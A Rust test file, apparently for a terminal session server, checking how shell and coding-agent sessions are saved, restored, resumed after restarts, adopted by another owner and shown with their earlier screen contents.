        assert!(saved.contains("resumed-"), "the agent resume command stays saved: {saved}");
    }

    let owner = Owner::start(&directory.0, "second", &store, true)?;
    let mut terminal = attach(&owner)?;
    expect_ready(&mut terminal)?;
    read_until(&mut terminal, "resumed-agent-folder")?;
    let mut other = owner.connect()?;
    send(&mut other, VIEW_ATTACH, &[[81; 16], [82; 16]].concat())?;
    expect_ready(&mut other)?;
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_shell_that_ignores_the_hangup_is_killed_after_the_grace_period() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let server = Server::bind(&directory.0.join("first"), |_| Ok(()), Shell::for_test())?
        .with_restore_store(store.clone())
        .with_run_directory(directory.0.clone())
        .with_restore_timing(fast_timing())
        .with_restart_grace(Duration::from_millis(300));
    let owner = Owner::run(directory.0.join("first"), server, false)?;
    let mut terminal = launch(&owner, &directory.0)?;
    send(&mut terminal, 3, b"trap '' HUP; echo trapped; exec sleep 200\n")?;
    read_until(&mut terminal, "trapped\r\n")?;
    assert_eq!(restart_action(&owner, "now")?.0, "restarting");
    let report = owner.wait_for_restart();
    assert_eq!((report.stopped, report.forced, report.abandoned), (1, 1, 0));
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn bad_restart_requests_get_one_plain_sentence() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    for (client, body, sentence) in [
        (&[0u8; 16][..], r#"{"action":"explode"}"#, "Unknown restart action"),
        (&[0u8; 16][..], r#"{"action":"now","extra":1}"#, "Invalid restart request"),
        (&[0u8; 16][..], "not json", "Invalid restart request"),
        (&[0u8; 16][..], "", "Invalid restart request"),
        (&[0u8; 4][..], r#"{"action":"now"}"#, "Invalid restart request"),
    ] {
        let (kind, payload) = restart_reply(&owner, client, body)?;
        assert_eq!(kind, END);
        assert_eq!(String::from_utf8_lossy(&payload), sentence, "{body}");
    }
    assert!(owner.restart_has_not_happened());
    assert_eq!(busy_agents(&owner), 0);
    Ok(())
}

/// A run that has typed its launcher, and where that launcher is.
fn typed_run(directory: &Path, timing: &RestoreTiming) -> (RestoreRun, PathBuf) {
    let mut run = RestoreRun::new("agent".into(), None, "typed".into());
    let launcher = typed_launcher(&run.advance(&idle_shell(directory), timing));
    assert_eq!(run.state(), ResumeState::Resuming);
    (run, launcher)
}

fn finished_with(
    directory: &Path,
    timing: &RestoreTiming,
    status: &str,
    prepare: impl FnOnce(&mut RestoreRun),
) -> io::Result<ResumeState> {
    let (mut run, launcher) = typed_run(directory, timing);
    prepare(&mut run);
    fs::write(launcher.with_extension("status"), status)?;
    run.advance(&idle_shell(directory), timing);
    Ok(run.state())
}

#[test]
fn a_run_that_cannot_start_records_why() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let elsewhere = directory.0.join("elsewhere");
    fs::create_dir(&elsewhere)?;
    let timing = RestoreTiming {
        prompt_wait: Duration::ZERO,
        network_expiry: Duration::ZERO,
        ..fast_timing()
    };
    let new = |folder: Option<PathBuf>| RestoreRun::new("agent".into(), folder, "why".into());
    let state = |mut run: RestoreRun, shell: ShellState<'_>, timing: &RestoreTiming| {
        run.advance(&shell, timing);
        run.state()
    };
    let failed = ResumeState::Failed;
    let shell = || idle_shell(&directory.0);
    assert_eq!(new(None).state(), ResumeState::Waiting);
    assert_eq!(
        state(
            new(None).without_integration(Some("none".into())),
            shell(),
            &timing
        ),
        failed(ResumeFailure::NoShellIntegration)
    );
    let silent = ShellState {
        prompt_ready: false,
        ..shell()
    };
    assert_eq!(
        state(new(None), silent, &timing),
        failed(ResumeFailure::NoPrompt)
    );
    let busy = ShellState {
        foreground_idle: false,
        ..shell()
    };
    assert_eq!(
        state(new(None), busy, &timing),
        failed(ResumeFailure::PaneBusy)
    );
    assert_eq!(
        state(new(Some(directory.0.join("gone"))), shell(), &timing),
        failed(ResumeFailure::FolderMissing)
    );
    assert_eq!(
        state(new(Some(elsewhere)), shell(), &timing),
        failed(ResumeFailure::WrongFolder)
    );
    let offline = ShellState {
        network: false,
        ..shell()
    };
    assert_eq!(
        state(new(None), offline, &timing),
        failed(ResumeFailure::NetworkTimeout)
    );
    let offline = ShellState {
        network: false,
        ..shell()
    };
    assert_eq!(
        state(new(None), offline, &fast_timing()),
        ResumeState::WaitingForNetwork
    );
    let nowhere = ShellState {
        scripts: None,
        ..shell()
    };
    assert_eq!(
        state(new(None), nowhere, &timing),
        failed(ResumeFailure::LaunchFailed)
    );
    let mut cancelled = new(None);
    cancelled.cancel_injection();
    assert_eq!(cancelled.state(), failed(ResumeFailure::Cancelled));
    Ok(())
}

#[test]
fn how_a_launcher_finishes_decides_the_outcome() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let path = directory.0.as_path();
    let failed = ResumeState::Failed;
    let mut timing = fast_timing();
    timing.backoff = Vec::new();
    let nothing = |_: &mut RestoreRun| {};
    assert_eq!(
        finished_with(path, &timing, "1", nothing)?,
        failed(ResumeFailure::AgentFailed)
    );
    assert_eq!(
        finished_with(path, &timing, "0", nothing)?,
        failed(ResumeFailure::Ended)
    );
    assert_eq!(
        finished_with(path, &timing, "130", RestoreRun::cancel_injection)?,
        failed(ResumeFailure::Cancelled)
    );
    assert_eq!(
        finished_with(path, &timing, "0", RestoreRun::agent_reported)?,
        ResumeState::Back
    );
    assert_eq!(
        finished_with(path, &timing, "1", RestoreRun::agent_reported)?,
        failed(ResumeFailure::AgentFailed),
        "a report does not outlast an early crash"
    );
    timing.early_failure_window = Duration::ZERO;
    for status in ["0", "1"] {
        assert_eq!(
            finished_with(path, &timing, status, nothing)?,
            ResumeState::Back
        );
    }

    // Still alive past the window is back, before it has exited at all.
    let (mut run, launcher) = typed_run(path, &timing);
    fs::write(
        launcher.with_extension("pid"),
        std::process::id().to_string(),
    )?;
    run.advance(&idle_shell(path), &timing);
    assert_eq!(run.state(), ResumeState::Back);

    let mut timing = fast_timing();
    timing.backoff = Vec::new();
    timing.launch_wait = Duration::ZERO;
    let (mut run, _launcher) = typed_run(path, &timing);
    run.advance(&idle_shell(path), &timing);
    assert_eq!(
        run.state(),
        failed(ResumeFailure::LaunchFailed),
        "it never started"
    );
    Ok(())
}

#[test]
fn a_retry_in_backoff_is_still_resuming() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let mut timing = fast_timing();
    timing.backoff = vec![Duration::from_secs(60)];
    let state = finished_with(&directory.0, &timing, "1", RestoreRun::agent_reported)?;
    assert_eq!(state, ResumeState::Resuming);
    Ok(())
}

fn status(owner: &Owner) -> io::Result<serde_json::Value> {
    let (kind, payload) = restart_reply(owner, &[0; 16], r#"{"action":"status"}"#)?;
    assert_eq!(
        kind,
        RESTART_STATUS,
        "{}",
        String::from_utf8_lossy(&payload)
    );
    Ok(serde_json::from_slice(&payload)?)
}

fn keys(value: &serde_json::Value) -> Vec<String> {
    let mut keys: Vec<String> = value
        .as_object()
        .map_or_else(Vec::new, |object| object.keys().cloned().collect());
    keys.sort();
    keys
}

fn sample() -> io::Result<serde_json::Value> {
    Ok(serde_json::from_str(include_str!(
        "../tests/fixtures/restart-status.json"
    ))?)
}

/// The one resume entry, as `(state, reason)`.
fn resume_of(owner: &Owner) -> (String, String) {
    let entry = status(owner)
        .map(|status| status["resumes"][0].clone())
        .unwrap_or_default();
    let text = |key: &str| entry[key].as_str().unwrap_or_default().to_owned();
    (text("state"), text("reason"))
}

fn wait_for_resume(owner: &Owner, state: &str, reason: &str) {
    wait_for(&format!("the resume to be {state} {reason}"), || {
        resume_of(owner) == (state.to_owned(), reason.to_owned())
    });
}

const RESTORED_SESSION: &str = "47474747-4747-4747-4747-474747474747";
const REPORT_SCRIPT: &str = "printf '\\033]7337;agent=claude;event=working\\007'\n";

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_resume_is_back_when_its_hook_reports_and_lists_the_working_agent() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    fs::write(work.join("agent.sh"), format!("{REPORT_SCRIPT}sleep 40\n"))?;
    let (owner, _terminal) = restart_with_command(&directory, &work, "sh agent.sh", online())?;
    // The window is 20 seconds, so only the report can have said so this soon.
    let asked = Instant::now();
    wait_for_resume(&owner, "back", "");
    assert!(asked.elapsed() < Duration::from_secs(15));
    let status = status(&owner)?;
    let sample = sample()?;
    let mut expected = keys(&sample);
    expected.retain(|key| key != "error");
    assert_eq!(keys(&status), expected);
    assert_eq!(keys(&status["agents"][0]), keys(&sample["agents"][0]));
    assert_eq!(keys(&status["resumes"][0]), keys(&sample["resumes"][3]));
    assert_eq!(status["agents"][0]["session"], RESTORED_SESSION);
    assert_eq!(status["resumes"][0]["session"], RESTORED_SESSION);
    assert_eq!(status["agents"][0]["activity"], "working");
    assert_eq!(status["agents"][0]["resumable"], true);
    assert_eq!(status["busy"], 1);
    assert_eq!(status["agentsTotal"], 1);
    assert_eq!(status["resumesTotal"], 1);
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_resume_is_back_when_it_stays_alive_past_the_window() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let timing = RestoreTiming {
        early_failure_window: Duration::from_millis(300),
        ..fast_timing()
    };
    let (owner, _terminal) = restart_with_timing(&directory, &work, "sleep 40", online(), timing)?;
    wait_for_resume(&owner, "back", "");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_failure_outlives_its_run_until_an_agent_reports_in_the_pane() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    fs::write(work.join("report.sh"), REPORT_SCRIPT)?;
    let (owner, mut terminal) = restart_with_command(&directory, &work, "false", online())?;
    wait_for_resume(&owner, "failed", "agentFailed");
    thread::sleep(Duration::from_millis(500));
    let failed = status(&owner)?;
    assert_eq!(keys(&failed["resumes"][0]), keys(&sample()?["resumes"][4]));
    assert_eq!(failed["resumesTotal"], 1);
    // A person resumes it by hand.
    send(&mut terminal, 3, b"sh report.sh\n")?;
    wait_for_resume(&owner, "back", "");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_failure_is_still_listed_after_its_shell_exits() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let (owner, mut terminal) = restart_with_command(&directory, &work, "true", online())?;
    wait_for_resume(&owner, "failed", "ended");
    send(&mut terminal, 3, b"exit\n")?;
    receive_end(&mut terminal)?;
    assert_eq!(resume_of(&owner), ("failed".into(), "ended".into()));
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_held_resume_waits_for_the_network_and_is_cancelled_by_typing() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let work = work_directory(&directory)?;
    let network = Arc::new(AtomicBool::new(false));
    let (owner, mut terminal) =
        restart_with_command(&directory, &work, "sleep 40", Arc::clone(&network))?;
    wait_for_resume(&owner, "waitingForNetwork", "");
    send(&mut terminal, 3, b"echo mine\n")?;
    wait_for_resume(&owner, "failed", "cancelled");
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_pane_that_could_not_be_restored_is_listed_as_failed() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let work = directory.0.join("gone-soon");
    fs::create_dir(&work)?;
    {
        let owner = Owner::start(&directory.0, "first", &store, false)?;
        let _terminal = launch(&owner, &work)?;
        set_restore(&owner, r#"{"command":"echo should-not-run"}"#)?;
        wait_for("the restore command to reach disk", || {
            stored(&store).contains("should-not-run")
        });
    }
    fs::remove_dir(&work)?;
    let owner = Owner::start(&directory.0, "second", &store, true)?;
    let status = status(&owner)?;
    assert_eq!(status["resumesTotal"], 1);
    assert_eq!(status["resumes"][0]["session"], RESTORED_SESSION);
    assert_eq!(resume_of(&owner), ("failed".into(), "folderMissing".into()));
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn the_agent_list_follows_what_each_agent_is_doing() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("restore.json");
    let owner = Owner::start(&directory.0, "first", &store, false)?;
    let mut terminal = launch(&owner, &directory.0)?;
    start_agent(&mut terminal)?;
    report_agent(&mut terminal, "awaitingInput")?;
    thread::sleep(Duration::from_millis(1100));
    let waiting = status(&owner)?;
    let agent = &waiting["agents"][0];
    assert_eq!(agent["activity"], "awaitingInput");
    assert_eq!(agent["resumable"], false);
    assert!(agent["forSeconds"].as_u64() >= Some(1), "{agent}");
    assert!(agent["quietSeconds"].as_u64() >= Some(1), "{agent}");
    assert_eq!(waiting["resumesTotal"], 0);
    report_agent(&mut terminal, "exited")?;
    let gone = status(&owner)?;
    assert_eq!(gone["busy"], 0);
    assert_eq!(gone["agentsTotal"], 0);
    assert_eq!(gone["agents"].as_array().map(Vec::len), Some(0));
    Ok(())
}

fn adopt(owner: &Owner, body: &[u8]) -> io::Result<(u8, Vec<u8>)> {
    let mut socket = owner.connect()?;
    send(&mut socket, crate::server::ADOPT, body)?;
    receive(&mut socket)
}

/// What a frontend sends on for the first session in a store.
fn left_behind(store: &Path) -> io::Result<Vec<u8>> {
    let (after_generation, mut records) =
        crate::restore::RestoreStore::new(store.to_path_buf()).load()?;
    let record = records.pop().ok_or(io::ErrorKind::NotFound)?;
    crate::restore::Adoption { record, after_generation, screen: false }.encode()
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_session_let_go_by_one_owner_is_brought_back_once_by_another() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let old_store = directory.0.join("old.json");
    let new_store = directory.0.join("new.json");
    let runs = directory.0.join("runs");
    {
        let old = Owner::start(&directory.0, "old", &old_store, false)?;
        let _terminal = launch(&old, &directory.0)?;
        set_restore(&old, &format!(r#"{{"command":"echo x >> {}"}}"#, runs.display()))?;
    }
    let mut state: serde_json::Value = serde_json::from_str(&stored(&old_store))?;
    // The old owner had restored shells of its own, and the record is older than the age limit.
    state["next_generation"] = 40.into();
    state["sessions"][0]["saved_at"] = 1.into();
    fs::write(&old_store, state.to_string())?;
    let body = left_behind(&old_store)?;

    {
        let new = Owner::start(&directory.0, "new", &new_store, true)?;
        for _ in 0..2 {
            assert_eq!(adopt(&new, &body)?, (crate::server::ADOPTED, SESSION.to_vec()));
        }
        assert!(stored(&new_store).contains(&hex::encode(SESSION)), "answered before it was saved");
        assert!(stored(&new_store).contains(r#""next_generation":41"#));
        expect_ready(&mut attach(&new)?)?;
        wait_for("the command to run", || stored(&runs) == "x\n");
        thread::sleep(Duration::from_millis(500));
        assert_eq!(stored(&runs), "x\n", "a repeated request ran the command again");
    }

    // The answer may have been lost with the owner. The next one has the session from its own
    // file, so a repeat starts nothing there either.
    let next = Owner::start(&directory.0, "next", &new_store, true)?;
    assert_eq!(adopt(&next, &body)?.0, crate::server::ADOPTED);
    let saved: serde_json::Value = serde_json::from_str(&stored(&new_store))?;
    assert_eq!(saved["sessions"].as_array().map(Vec::len), Some(1));
    assert_eq!(saved["next_generation"], 42);
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_session_that_cannot_be_saved_or_started_is_not_taken_over() -> io::Result<()> {
    use std::os::unix::fs::{DirBuilderExt, PermissionsExt};
    let directory = TestDirectory::new()?;
    let old_store = directory.0.join("old.json");
    let work = directory.0.join("work");
    let state = directory.0.join("state");
    fs::create_dir(&work)?;
    fs::DirBuilder::new().mode(0o700).create(&state)?;
    {
        let old = Owner::start(&directory.0, "old", &old_store, false)?;
        let _terminal = launch(&old, &work)?;
        wait_for("the session to be saved", || !stored(&old_store).is_empty());
    }
    let body = left_behind(&old_store)?;
    let new = Owner::start(&directory.0, "new", &state.join("new.json"), true)?;

    let elsewhere = directory.0.join("elsewhere");
    fs::rename(&work, &elsewhere)?;
    assert_eq!(adopt(&new, &body)?.0, END, "a shell was started outside its folder");
    fs::rename(&elsewhere, &work)?;

    fs::set_permissions(&state, fs::Permissions::from_mode(0o500))?;
    let unsaved = adopt(&new, &body);
    let attached = attach(&new).and_then(|mut socket| receive(&mut socket));
    fs::set_permissions(&state, fs::Permissions::from_mode(0o700))?;
    assert_eq!(unsaved?.0, END, "taken over without being saved");
    assert_eq!(attached?.0, END, "a session that was refused is being served");

    assert_eq!(adopt(&new, &body)?.0, crate::server::ADOPTED, "a refusal must not be final");
    Ok(())
}

#[test]
fn a_relay_client_cannot_ask_an_owner_to_take_over_a_session() {
    assert!(!crate::server::valid_relay_request(crate::server::ADOPT, &[72; 64], &CLIENT));
}

const GEOMETRY: myterm_terminal_state::Geometry = myterm_terminal_state::Geometry {
    columns: 60,
    rows: 12,
    cell_width: 9,
    cell_height: 16,
};

fn attach_checkpoint(owner: &Owner) -> io::Result<Vec<u8>> {
    let mut socket = owner.connect()?;
    send(&mut socket, 12, &[SESSION, VIEWER_OF_SCREEN].concat())?;
    crate::tests::receive_checkpoint(&mut socket).map(|(_, _, snapshot)| snapshot)
}

const VIEWER_OF_SCREEN: [u8; 16] = [77; 16];

/// The rows that were written to, as they look.
fn shown(checkpoint: &[u8]) -> io::Result<Vec<u8>> {
    myterm_terminal_state::History::from_checkpoint(checkpoint).map(|history| history.output)
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_session_starts_with_the_screen_it_had() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("new.json");
    let mut earlier = myterm_terminal_state::TerminalState::new(GEOMETRY)?;
    for line in 0..300 {
        earlier.advance(
            format!("\x1b[38;5;{}mline {line}\x1b[m \u{1f600} \x1b]8;;https://example.test/{line}\x1b\\link\x1b]8;;\x1b\\ \r\n", line % 256).as_bytes(),
        )?;
    }
    earlier.advance(b"\x1b[?1049h\x1b[?1003hfull screen")?;
    let history = myterm_terminal_state::History::from_checkpoint(&earlier.checkpoint(1)?)?;
    let options: crate::session::LaunchOptions = serde_json::from_value(serde_json::json!({
        "shell": "/bin/sh", "arguments": ["-c", "stty size; exec sleep 60"], "cwd": "/",
        "columns": 80, "rows": 24, "cellWidth": 8, "cellHeight": 15,
    }))?;
    let record = crate::restore::SavedSession::new(SESSION, CLIENT, true, &options);
    let owner = Owner::start(&directory.0, "new", &store, true)?;
    crate::screen::SavedScreen { geometry: history.geometry, output: history.output.clone() }
        .save(&directory.0, &SESSION)?;
    assert_eq!(crate::screen::saved(&directory.0)?, [SESSION]);
    let body = crate::restore::Adoption { record, after_generation: 5, screen: true }.encode()?;
    assert_eq!(adopt(&owner, &body)?, (crate::server::ADOPTED, SESSION.to_vec()));
    let wanted = [&history.output[..], b"12 60\r\n"].concat();
    wait_for("the earlier lines and the new shell under them", || {
        attach_checkpoint(&owner).and_then(|checkpoint| shown(&checkpoint)).is_ok_and(|shown| shown == wanted)
    });
    crate::screen::remove(&directory.0, &SESSION);
    assert!(crate::screen::saved(&directory.0)?.is_empty());
    Ok(())
}

#[test]
#[cfg_attr(not(feature = "offline-tests"), ignore = "offline: sessions")]
fn a_launch_shows_the_text_it_is_given_and_does_not_save_it() -> io::Result<()> {
    let directory = TestDirectory::new()?;
    let store = directory.0.join("new.json");
    let owner = Owner::start(&directory.0, "new", &store, true)?;
    let launch = |checkpoint: bool| -> io::Result<(u8, Vec<u8>)> {
        let mut request = [SESSION, CLIENT].concat();
        let mut options = serde_json::json!({
            "shell": "/bin/sh", "arguments": ["-c", "printf now; exec sleep 60"], "cwd": "/",
            "columns": 60, "rows": 12, "history": "then\nmore\u{1b}[6n",
        });
        if checkpoint {
            options["cellWidth"] = 9.into();
            options["cellHeight"] = 16.into();
        }
        request.extend(serde_json::to_vec(&options)?);
        let mut socket = owner.connect()?;
        send(&mut socket, if checkpoint { 11 } else { LAUNCH }, &request)?;
        receive(&mut socket)
    };
    assert_eq!(launch(false)?.0, END, "a terminal without a saved state took text it cannot show");
    assert_eq!(launch(true)?.0, READY);
    wait_for("the text and the shell's output under it", || {
        attach_checkpoint(&owner)
            .and_then(|checkpoint| shown(&checkpoint))
            .is_ok_and(|shown| shown == b"then\r\nmore\r\nnow\r\n")
    });
    wait_for("the session to be saved", || stored(&store).contains(&hex::encode(SESSION)));
    assert!(!stored(&store).contains("history"));
    Ok(())
}

#[path = "shell_integration_tests.rs"]
mod shell_integration;
